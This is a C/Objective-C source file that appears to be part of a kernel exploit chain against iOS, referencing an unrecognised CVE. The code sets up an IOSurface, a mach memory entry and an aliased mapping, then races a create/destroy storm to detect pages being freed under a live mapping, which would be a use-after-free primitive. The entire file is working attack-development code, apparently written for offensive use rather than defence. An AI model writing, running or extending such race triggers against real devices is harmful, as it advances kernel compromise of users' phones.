// pgfree.c — page-free-under-mapping oracle for direction 13 + CVE-2026-112477.
//
// Question: can the IOSurface create/destroy storm (the 19-21% window the
// race oracle measures on this device) release the backing pages of a surface
// while a mach memory entry and a second mapping over those pages are alive?
//
// Chain (direction 13's five steps, steps 1-3):
//   1. IOSurfaceCreate with IOSurfaceMemoryRegion = "PurpleGfxMem" (contiguous)
//   2. mach_make_memory_entry_64 over the surface base
//   3. mach_vm_map with that entry (alias, copy=false)
// Every page of the surface carries a marker; the oracle samples the alias
// every 50 ms while a create/destroy storm runs.
//
// If a page ever stops holding its marker, the kernel replaced memory under a
// live mapping — the memory-safety bug direction 13 is missing.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <pthread.h>
#include <unistd.h>
#include <time.h>
#include <mach/mach.h>
/* the SDK refuses <mach/mach_vm.h>; the two calls we need are declared here */extern kern_return_t mach_vm_map(
    vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t initial_size,
    mach_vm_offset_t mask, int flags, mach_port_t object,
    memory_object_offset_t offset, boolean_t copy,
    vm_prot_t current_protection, vm_prot_t max_protection,
    vm_inherit_t inheritance);
extern kern_return_t mach_vm_deallocate(
    vm_map_t target_task, mach_vm_address_t address, mach_vm_size_t size);
#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <IOKit/IOReturn.h>
#include "sptm_compat.h"

#define PGF_PAGES      8
#define PGF_PAGE       16384
#define PGF_SIZE       (PGF_PAGES * PGF_PAGE)
#define PGF_MARK       0x50474652u   /* 'PGFR' */
#define PGF_STORM_POOL 32
#define PGF_LOG_SIZE   4096

static char g_logbuf[PGF_LOG_SIZE];
static size_t g_logbuf_len = 0;

#define PGFLOG(fmt, ...) do { \
    SPTM_LOG("[PGFREE] " fmt, ##__VA_ARGS__); \
    int _n = snprintf(g_logbuf + g_logbuf_len, \
                      PGF_LOG_SIZE - g_logbuf_len, \
                      "[PGFREE] " fmt "\n", ##__VA_ARGS__); \
    if (_n > 0) { \
        size_t _avail = PGF_LOG_SIZE - 1 - g_logbuf_len; \
        g_logbuf_len += ((size_t)_n < _avail) ? (size_t)_n : _avail; \
    } \
} while (0)

static IOSurfaceRef g_surf = NULL;
static mach_port_t g_entry = MACH_PORT_NULL;
static mach_vm_address_t g_alias = 0;
static uint8_t *g_base = NULL;

static volatile int g_storm_running = 0;
static volatile uint64_t g_storm_iters = 0;
static volatile uint64_t g_storm_anomalies = 0;
static volatile uint64_t g_sample_checks = 0;
static volatile int g_broken_page = -1;      /* first page whose marker changed */
static uint32_t g_broken_bytes[8];           /* first 32 bytes of that page */
static int g_up = 0;

static void pgf_log_marker(uint32_t *dst, int page) {
    /* page i holds: 'PGFR', i, then 0xA5 fill */
    dst[0] = PGF_MARK;
    dst[1] = (uint32_t)page;
    for (int j = 2; j < 8; j++) dst[j] = 0xA5A5A5A5u;
}

static int pgf_page_ok(volatile uint32_t *p, int page) {
    return p[0] == PGF_MARK && p[1] == (uint32_t)page && p[2] == 0xA5A5A5A5u;
}

static IOSurfaceRef pgf_make_surface(void) {
    NSDictionary *props = @{
        (id)kIOSurfaceWidth:           @(1024),
        (id)kIOSurfaceHeight:          @(32),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfaceBytesPerRow:     @(4096),
        (id)kIOSurfaceAllocSize:       @(PGF_SIZE),
        (id)@"IOSurfaceMemoryRegion":  @"PurpleGfxMem",
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

static NSDictionary *storm_props(void) {
    return @{
        (id)kIOSurfaceWidth:           @(64),
        (id)kIOSurfaceHeight:          @(64),
        (id)kIOSurfaceBytesPerRow:     @(256),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };
}

/* the create/destroy storm, mirroring iosurface_race.m mode 0 */
static void *storm_thread(void *arg) {
    (void)arg;
    IOSurfaceRef *pool = calloc(PGF_STORM_POOL, sizeof(IOSurfaceRef));
    unsigned seed = (unsigned)time(NULL) ^ (unsigned)(uintptr_t)arg;
    int slot = 0;
    while (g_storm_running) {
        IOSurfaceRef old = pool[slot];
        uint32_t id_before = old ? IOSurfaceGetID(old) : 0;
        if (old) CFRelease(old);
        IOSurfaceRef fresh = IOSurfaceCreate((__bridge CFDictionaryRef)storm_props());
        if (!fresh) { seed = seed * 1103515245u + 12345u; slot = seed % PGF_STORM_POOL; continue; }
        uint32_t id_after = IOSurfaceGetID(fresh);
        if (old && id_before != 0 && id_after == id_before)
            __sync_fetch_and_add(&g_storm_anomalies, 1);
        pool[slot] = fresh;
        __sync_fetch_and_add(&g_storm_iters, 1);
        seed = seed * 1103515245u + 12345u;
        slot = (int)(seed % PGF_STORM_POOL);
    }
    for (int i = 0; i < PGF_STORM_POOL; i++) if (pool[i]) CFRelease(pool[i]);
    free(pool);
    return NULL;
}

/* returns a description of the first broken page, or NULL if all intact */
static const char *pgf_sample(char *out, size_t outn) {
    volatile uint32_t *alias = (volatile uint32_t *)g_alias;
    for (int i = 0; i < PGF_PAGES; i++) {
        volatile uint32_t *p = alias + (size_t)i * (PGF_PAGE / 4);
        g_sample_checks++;
        if (!pgf_page_ok(p, i) && g_broken_page < 0) {
            g_broken_page = i;
            for (int j = 0; j < 8; j++) g_broken_bytes[j] = p[j];
            snprintf(out, outn,
                     "BROKEN page=%d w0=%08x w1=%08x w2=%08x w3=%08x",
                     i, p[0], p[1], p[2], p[3]);
            return out;
        }
    }
    return NULL;
}

const char *b27_pgfree_run(double seconds_) {
    g_logbuf_len = 0;
    g_logbuf[0] = 0;
    if (!g_up) {
        /* step 1: the contiguous surface */
        g_surf = pgf_make_surface();
        if (!g_surf) { PGFLOG("surface create failed"); return "pgfree: surface failed"; }
        IOReturn l = IOSurfaceLock(g_surf, 0x1, 0);   /* kIOSurfaceLockReadOnly */
        (void)l;
        g_base = (uint8_t *)IOSurfaceGetBaseAddress(g_surf);
        if (!g_base) {
            IOSurfaceUnlock(g_surf, 0, 0);
            CFRelease(g_surf); g_surf = NULL;
            PGFLOG("no base address");
            return "pgfree: no base";
        }
        uint32_t *w = (uint32_t *)g_base;
        for (int i = 0; i < PGF_PAGES; i++)
            pgf_log_marker(w + (size_t)i * (PGF_PAGE / 4), i);
        IOSurfaceUnlock(g_surf, 0, 0);

        /* step 2: memory entry over the surface base */
        mach_vm_size_t esz = PGF_SIZE;
        kern_return_t k = mach_make_memory_entry_64(
            mach_task_self(), &esz, (memory_object_offset_t)(uintptr_t)g_base,
            VM_PROT_READ | VM_PROT_WRITE, &g_entry, MACH_PORT_NULL);
        if (k != KERN_SUCCESS || g_entry == MACH_PORT_NULL) {
            PGFLOG("entry failed 0x%x", k);
            return "pgfree: entry failed";
        }
        /* step 3: the alias */
        g_alias = 0;
        k = mach_vm_map(mach_task_self(), &g_alias, esz, 0, VM_FLAGS_ANYWHERE,
                        g_entry, 0, FALSE,
                        VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE,
                        VM_INHERIT_SHARE);
        if (k != KERN_SUCCESS) {
            PGFLOG("alias failed 0x%x", k);
            mach_port_deallocate(mach_task_self(), g_entry);
            g_entry = MACH_PORT_NULL;
            return "pgfree: alias failed";
        }
        /* verify the alias shows the markers */
        g_broken_page = -1;
        char brk[128];
        if (pgf_sample(brk, sizeof brk)) {
            PGFLOG("alias DOES NOT show markers: %s", brk);
            return "pgfree: alias mismatch";
        }
        g_up = 1;
        PGFLOG("chain up surf=%p entry=%#x alias=%#llx pages=%d",
               (void *)g_surf, g_entry, (unsigned long long)g_alias, PGF_PAGES);
    }

    /* storm thread + sampling loop */
    if (seconds_ < 1) seconds_ = 5;
    if (seconds_ > 120) seconds_ = 120;
    int secs = (int)seconds_;
    g_storm_running = 1;
    pthread_t th;
    pthread_create(&th, NULL, storm_thread, NULL);

    static char result[4096];
    size_t off = 0;
    off += (size_t)snprintf(result + off, sizeof result - off, "pgfree %ds:", secs);
    for (int s = 0; s < secs && g_broken_page < 0; s++) {
        for (int ms = 0; ms < 20 && g_broken_page < 0; ms++) {   /* 20 x 50 ms */
            char brk[128];
            if (pgf_sample(brk, sizeof brk)) {
                off += (size_t)snprintf(result + off, sizeof result - off,
                                        " BROKEN@%d.%03ds %s", s, ms * 50, brk);
            }
            usleep(50000);
        }
        if (g_broken_page < 0 && (s % 5 == 4))
            off += (size_t)snprintf(result + off, sizeof result - off,
                                    " t%ds iters=%llu anom=%llu", s + 1,
                                    (unsigned long long)g_storm_iters,
                                    (unsigned long long)g_storm_anomalies);
    }
    g_storm_running = 0;
    pthread_join(th, NULL);

    if (g_broken_page >= 0) {
        off += (size_t)snprintf(result + off, sizeof result - off,
                                " FIRST-BROKEN page=%d bytes:", g_broken_page);
        for (int j = 0; j < 8; j++)
            off += (size_t)snprintf(result + off, sizeof result - off, " %08x",
                                    g_broken_bytes[j]);
    } else {
        off += (size_t)snprintf(result + off, sizeof result - off,
                                " intact iters=%llu anom=%llu checks=%llu",
                                (unsigned long long)g_storm_iters,
                                (unsigned long long)g_storm_anomalies,
                                (unsigned long long)g_sample_checks);
    }
    PGFLOG("run done: %s", result);
    return result;
}

void b27_pgfree_stop(void) {
    g_storm_running = 0;
    if (!g_up) return;
    if (g_alias) {
        mach_vm_deallocate(mach_task_self(), g_alias, PGF_SIZE);
        g_alias = 0;
    }
    if (g_entry != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), g_entry);
        g_entry = MACH_PORT_NULL;
    }
    if (g_surf) { CFRelease(g_surf); g_surf = NULL; }
    g_base = NULL;
    g_up = 0;
    g_broken_page = -1;
    g_sample_checks = 0;
    PGFLOG("torn down");
}

const char *b27_pgfree_log(void) { return g_logbuf; }

const char *b27_pgfree_state(void) {
    static char out[256];
    snprintf(out, sizeof out,
             "up=%d broken=%d iters=%llu anom=%llu checks=%llu",
             g_up, g_broken_page,
             (unsigned long long)g_storm_iters,
             (unsigned long long)g_storm_anomalies,
             (unsigned long long)g_sample_checks);
    return out;
}
